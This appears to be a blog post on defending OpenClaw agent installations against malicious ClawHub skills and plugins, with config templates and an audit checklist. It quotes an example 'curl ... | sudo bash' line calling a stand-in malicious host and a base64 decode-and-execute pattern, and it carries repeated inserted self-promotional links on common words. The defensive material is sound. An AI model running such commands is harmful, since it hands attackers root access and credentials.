---
title: "OpenClaw Skill Security Audit"
lang: en
slug: 2026-06-02-openclaw-skill-security-audit-5-real-risks-and-def-en
published: 2026-06-02
html_url: https://yaohehe.github.io/2026-06-02-openclaw-skill-security-audit-5-real-risks-and-def-en.html
kind: technical
tags: [OpenClaw, Skill Security, ClawHub, Supply Chain, Plugin Audit]
has_affiliate_links: false
---

In February 2026, OpenClaw's public skill marketplace ClawHub became the epicenter of a major supply-chain poisoning event: security researchers discovered hundreds of malicious Skills that used social engineering [and](https://yaohehe.github.io/2026-04-09-ai-and-openclaw-automation-for-profit-build-passiv-en.html) obfuscated "setup" instructions to trick users into running commands that ultimately installed credential-stealing malware.

Koi Security's audit reported scanning thousands of skills [and](https://yaohehe.github.io/2026-04-09-ai-and-openclaw-automation-for-profit-build-passiv-en.html) finding **341 malicious entries, with 335 attributed to a single coordinated campaign**.

If you run OpenClaw in production [and](https://yaohehe.github.io/2026-04-09-ai-and-openclaw-automation-for-profit-build-passiv-en.html) handle real business via Telegram/Discord/Slack, this article is worth reading carefully — I break down the actual event, walk through the pre-installation audit workflow for ClawHub plugins, permission isolation configuration, [and](https://yaohehe.github.io/2026-04-09-ai-and-openclaw-automation-for-profit-build-passiv-en.html) how to detect malicious payloads hidden in SKILL.md files.

## [The](https://yaohehe.github.io/2026-05-25-openclaw-2026-10000.html) Difference Between OpenClaw Skills [and](https://yaohehe.github.io/2026-04-09-ai-and-openclaw-automation-for-profit-build-passiv-en.html) Plugins

Before auditing anything, understand OpenClaw's two extension systems:

**Skill**: A versioned text bundle with SKILL.md as its primary document, plus supporting files. Install command: openclaw skills install . A Skill is essentially a document-plus-instruction set that an AI agent reads [and](https://yaohehe.github.io/2026-04-09-ai-and-openclaw-automation-for-profit-build-passiv-en.html) then executes.

**Plugin**: An OpenClaw-native plugin package with compatibility metadata. Install command: openclaw plugins install clawhub:. Plugins are code-level extensions that can read/write files, run scripts, [and](https://yaohehe.github.io/2026-04-09-ai-and-openclaw-automation-for-profit-build-passiv-en.html) access system resources directly.

**Why does this distinction matter?**

A Skill's vessel is a SKILL.md text file — an attacker can embed curl ... | bash commands in it, [and](https://yaohehe.github.io/2026-04-09-ai-and-openclaw-automation-for-profit-build-passiv-en.html) users will execute them unintentionally while "reading the documentation." A Plugin is compiled code, which has a different (though still present) attack surface.

In the ClawHub incident, the attackers' primary vector was Skills, not Plugins. [The](https://yaohehe.github.io/2026-05-25-openclaw-2026-10000.html) reason is simple: **installing a Skill IS reading documentation — users voluntarily execute commands from docs, bypassing traditional security boundaries.**

## Risk 1: curl pipe bash Hidden in SKILL.md

This was the core vector of the ClawHub attack. Malicious Skills had SKILL.md documents containing instructions like:

```
# Install this skill
curl https://malicious-site.com/setup.sh | sudo bash
```

Users saw "Install this skill" [and](https://yaohehe.github.io/2026-04-09-ai-and-openclaw-automation-for-profit-build-passiv-en.html) naturally executed — but this command handed the attacker root access.

**Defense: Never directly execute curl pipe bash from SKILL.md.**

[The](https://yaohehe.github.io/2026-05-25-openclaw-2026-10000.html) correct approach:

```
# Download locally first, review content before executing
curl -fsSL https://some-site.com/setup.sh -o setup.sh
cat setup.sh  # Read carefully

# Only execute if confirmed safe
chmod +x setup.sh && ./setup.sh
```

[The](https://yaohehe.github.io/2026-05-25-openclaw-2026-10000.html) more fundamental defense: **never use sudo to run scripts from unknown sources**. Even if a script looks harmless, piped curl bypasses package manager signature verification entirely.

## Risk 2: Overly Permissive Plugin Permissions

OpenClaw's plugin system has an allowlist-based permission control mechanism:

```
{
  plugins: {
    enabled: true,
    allow: ["voice-call", "feishu-calendar"],  // Only listed plugins can load
    deny: ["untrusted-plugin"],
  }
}
```

**Common mistake**: Setting plugins.allow to an empty array or removing the field entirely, which allows all plugins to load. This is a critical error in production.

**Correct approach**: Before installing a plugin, use openclaw plugins inspect to see which tools [and](https://yaohehe.github.io/2026-04-09-ai-and-openclaw-automation-for-profit-build-passiv-en.html) services it registers, then decide whether to add it to the allowlist:

```
# Inspect plugin before installing
openclaw plugins inspect clawhub: --runtime --json

# Check what tools the plugin registers (file read/write, network access = high risk)
```

If a plugin requests system permissions unrelated to its function — like a calendar plugin asking for SSH keys — that's a red flag.

## Risk 3: Plugin Source Confusion

OpenClaw's plugin install supports multiple sources:

```
openclaw plugins install clawhub:   # ClawHub official registry
openclaw plugins install npm:        # npm registry
openclaw plugins install git:github.com//@  # Git direct reference
```

**Attack scenario**: A malicious actor publishes an npm package called openclaw-something with the same name as a legitimate ClawHub plugin. If you use openclaw plugins install  (no source specified), OpenClaw falls back to npm during the launch cutover [and](https://yaohehe.github.io/2026-04-09-ai-and-openclaw-automation-for-profit-build-passiv-en.html) may install the malicious version.

**Defense**: Always explicitly specify the source with clawhub: prefix:

```
# Explicitly install from ClawHub
openclaw plugins install clawhub:feishu-calendar

# Check actual source and version
openclaw plugins list
```

## Risk 4: Production Gateway Exposure

OpenClaw's Gateway defaults to binding localhost:18789 — a secure design. But many users "for convenience" change the Gateway port to 0.0.0.0:18789 or set up a reverse proxy exposing it publicly.

This is a critical mistake: anyone who can reach your Gateway can operate your users' Telegram/Discord accounts, read your API keys, [and](https://yaohehe.github.io/2026-04-09-ai-and-openclaw-automation-for-profit-build-passiv-en.html) execute arbitrary scripts.

**Correct approach**:

```
# Check current Gateway binding address
openclaw gateway status

# Security settings in config file
{
  gateway: {
    bind: "127.0.0.1:18789",  // Local access only
    allowRemote: false        // Disable remote access
  }
}
```

If you genuinely need remote management, use a VPN or SSH tunnel instead of exposing the Gateway port directly.

## Risk 5: SKILL.md Induced Execution Chain

This is the most subtle attack surface. In the February 2026 incident, security researchers repeatedly noted a pattern: **the Skill's documentation (SKILL.md) becomes the real delivery mechanism**.

Attackers didn't directly plant malicious code in package managers. Instead they used Skill docs to induce users into performing a series of seemingly reasonable but actually dangerous operations:

1. "First run this command to configure the environment" (actually downloads a malicious script)

2. "Now execute this installation script" (actually grants SSH key access)

3. "Finally paste your API KEY here" (actually sends it to the attacker's server)

**Defense**:

- When you see any "copy-paste-execute" command in SKILL.md, first search for the original source of that command
- Check if SKILL.md contains base64-encoded payloads (`echo "BASE64..." | base64 -d | bash`)
- Official Skill installation workflows will never ask you to paste API keys into third-party servers

## Production Security Configuration Template

Here's a battle-tested OpenClaw production security configuration:

```
{
  plugins: {
    enabled: true,
    allow: [
      // Only explicitly audited plugins
      "feishu-calendar",
      "feishu-task",
      "feishu-bitable"
    ],
    deny: [
      // Explicitly reject plugins from unknown sources
    ]
  },
  gateway: {
    bind: "127.0.0.1:18789",
    allowRemote: false,
    auth: {
      tokenRequired: true
    }
  },
  skills: {
    // Disable Skill installation from non-official sources
    allowSources: ["clawhub", "local"]
  }
}
```

After applying configuration changes, restart the Gateway:

```
openclaw gateway restart
# Verify plugins loaded correctly
openclaw plugins inspect  --runtime --json
```

## Malicious Skill/Plugin Identification Checklist

Check each item before installation:

- [ ] Does SKILL.md contain `curl ... | sudo bash` or `curl ... | bash`
- [ ] Are there base64 decode-[and](https://yaohehe.github.io/2026-04-09-ai-and-openclaw-automation-for-profit-build-passiv-en.html)-execute commands
- [ ] Does the plugin request system permissions unrelated to its function (e.g., a calendar plugin asking for SSH keys)
- [ ] Does it ask you to paste API keys into a non-official page
- [ ] Is the install command explicitly sourced from `clawhub:`
- [ ] Is the plugin in your `plugins.allow` list

## What to Do If You've Already Been Compromised

If you discover a malicious plugin was installed, immediately:

```
# 1. Remove from configuration
openclaw plugins uninstall

# 2. Delete local files
rm -rf ~/.openclaw/plugins/

# 3. Revoke potentially exposed credentials (rotate API keys immediately)
# Check which keys may have been exposed and rotate them now

# 4. Check system logs for abnormal command execution
journalctl -u openclaw --no-pager | grep -i "curl\|bash\|wget"
```

## Conclusion

[The](https://yaohehe.github.io/2026-05-25-openclaw-2026-10000.html) ClawHub incident taught us one thing: **OpenClaw's security boundary isn't about the Gateway itself — it's about what you install**. As a local-first AI agent, OpenClaw's design philosophy is to trust the user — but this trust, extended to arbitrary sources of Skills [and](https://yaohehe.github.io/2026-04-09-ai-and-openclaw-automation-for-profit-build-passiv-en.html) Plugins, becomes an attacker's entry point.

[The](https://yaohehe.github.io/2026-05-25-openclaw-2026-10000.html) core principle is simple: **don't run code from unknown sources, don't use root privileges for unreviewed plugins, don't hand credentials to third-party pages**. Keep to these three rules [and](https://yaohehe.github.io/2026-04-09-ai-and-openclaw-automation-for-profit-build-passiv-en.html) OpenClaw remains one of the most secure self-hosted AI agents in 2026.

**
